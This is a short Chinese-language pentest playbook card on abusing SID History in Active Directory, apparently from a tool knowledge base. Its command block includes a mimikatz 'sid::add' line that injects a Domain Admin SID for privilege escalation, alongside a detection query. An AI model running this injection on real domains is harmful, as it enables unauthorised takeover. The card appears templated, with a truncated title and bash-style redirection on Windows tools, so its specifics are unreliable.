---
title: "ROD 与 SID History"
severity: medium
product: ""
versions: ""
ports: ""
keywords: "rod,sid,history,next-gen,ad,rodc-abuse,md,history｜内网ad攻击·域控支配阶段｜rod,域控支配阶段,——,实操命令链"
entry: "- 命令输出与预期一致（exit=0 / 返回数据结构完整）"
verified: false
sources: "HACKSEEK · next-gen/ad/rodc-abuse.md"
---

# ROD 与 SID History

> 域：内网AD攻击 · 阶段：域控支配 · 难度：高阶
> 定位：ROD 与 SID History（域控支配阶段）—— 实操命令链

## 目标与场景
在授权内网测试中完成「ROD 与 SID History」。SID History 残留=旧迁移后门：审计与滥用双向知识。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
Get-DomainObject -Identity DA -Properties sidhistory 2>/dev/null
mimikatz sid::add /sam:u /new:DA_SID 2>/dev/null  # 需高权
# SID History 检测：Get-DomainUser -LDAPFilter '(sidHistory=*)'
```

## 验证方法
- 命令输出与预期一致（exit=0 / 返回数据结构完整）
- 把关键输出原文贴进测试记录，标注时间与来源

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：rodc-abuse
- 用 skill_search 检索：内网
- 用 skill_search 检索：域控支配
